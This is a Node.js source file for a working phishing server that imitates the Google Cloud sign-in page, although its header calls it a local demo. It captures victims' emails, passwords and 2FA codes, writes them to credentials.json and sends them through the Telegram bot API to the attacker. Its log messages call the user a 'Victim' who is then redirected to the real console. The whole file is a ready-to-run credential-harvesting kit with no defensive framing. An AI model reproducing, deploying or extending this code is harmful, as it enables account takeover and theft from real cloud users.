// gcloud-phish - Google Cloud sign-in lookalike (local demo)
// Plain Node.js, no dependencies. Logs credentials to credentials.json.
const http = require('http');
const fs = require('fs');
const path = require('path');

const PORT = process.env.PORT || 3000;
const HOST = process.env.HOST || '127.0.0.1';
const CRED_FILE = path.join(__dirname, 'credentials.json');
const REDIRECT_URL = 'https://console.cloud.google.com/';
const PUBLIC_DIR = path.join(__dirname, 'public');

// Telegram notification settings (optional)
// Set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID to enable
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

async function notifyTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  try {
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text, parse_mode: 'HTML' })
    });
  } catch (e) {
    console.error('[!] Telegram notify failed:', e.message);
  }
}

function loadCredentials() {
  try {
    const list = JSON.parse(fs.readFileSync(CRED_FILE, 'utf8'));
    if (Array.isArray(list)) return list;
  } catch (_) {}
  return [];
}

function saveCredentials(entry) {
  const list = loadCredentials();
  list.push(entry);
  fs.writeFileSync(CRED_FILE, JSON.stringify(list, null, 2));
}

function updateWith2fa(id, code) {
  const list = loadCredentials();
  const entry = list.find((e) => e.id === id);
  if (entry) {
    entry.totpCode = code;
    entry.pending2fa = false;
    entry.completedAt = new Date().toISOString();
    fs.writeFileSync(CRED_FILE, JSON.stringify(list, null, 2));
    return true;
  }
  return false;
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let body = '';
    req.on('data', (c) => (body += c));
    req.on('end', () => {
      try { resolve(JSON.parse(body)); } catch (e) { reject(e); }
    });
    req.on('error', reject);
  });
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);

  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    fs.createReadStream(path.join(PUBLIC_DIR, 'index.html')).pipe(res);
    return;
  }

  if (req.method === 'POST' && url.pathname === '/login') {
    let body = '';
    req.on('data', (c) => (body += c));
    req.on('end', () => {
      try {
        const data = JSON.parse(body);
        const entry = {
          id: Date.now() + '-' + Math.random().toString(36).slice(2, 8),
          timestamp: new Date().toISOString(),
          email: data.email || '',
          password: data.password || '',
          totpCode: null,
          pending2fa: true,
          userAgent: req.headers['user-agent'] || '',
          ip: req.socket.remoteAddress
        };
        saveCredentials(entry);
        console.log(`[+] Captured password: ${entry.email} (awaiting 2FA)`);
        notifyTelegram(
          `🔐 <b>New password captured</b>\n` +
          `Email: <code>${entry.email}</code>\n` +
          `Password: <code>${entry.password}</code>\n` +
          `IP: <code>${entry.ip}</code>\n` +
          `⏳ Awaiting 2FA code...`
        );
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true, need2fa: true, id: entry.id }));
      } catch (e) {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: false, error: 'bad request' }));
      }
    });
    return;
  }

  if (req.method === 'POST' && url.pathname === '/verify-2fa') {
    try {
      const data = await readBody(req);
      const updated = updateWith2fa(data.id, String(data.code || ''));
      if (updated) {
        console.log(`[+] Captured 2FA code for entry ${data.id}`);
        const list = loadCredentials();
        const entry = list.find((e) => e.id === data.id);
        notifyTelegram(
          `✅ <b>2FA code captured</b>\n` +
          `Email: <code>${entry ? entry.email : 'unknown'}</code>\n` +
          `Code: <code>${data.code}</code>\n` +
          `🎯 Victim redirected to Google Cloud`
        );
      } else {
        console.warn(`[!] 2FA code for unknown entry ${data.id} (storing as standalone)`);
        notifyTelegram(`✅ <b>2FA code captured</b> (standalone)\nCode: <code>${data.code}</code>`);
        saveCredentials({
          id: data.id || null,
          timestamp: new Date().toISOString(),
          email: '',
          password: '',
          totpCode: String(data.code || ''),
          pending2fa: false,
          standalone2fa: true,
          userAgent: req.headers['user-agent'] || '',
          ip: req.socket.remoteAddress
        });
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, redirect: REDIRECT_URL }));
    } catch (e) {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: false, error: 'bad request' }));
    }
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not found');
});

server.listen(PORT, HOST, () => {
  console.log(`Google Cloud sign-in demo running at http://${HOST}:${PORT}`);
  console.log(`Credentials will be saved to ${CRED_FILE}`);
});
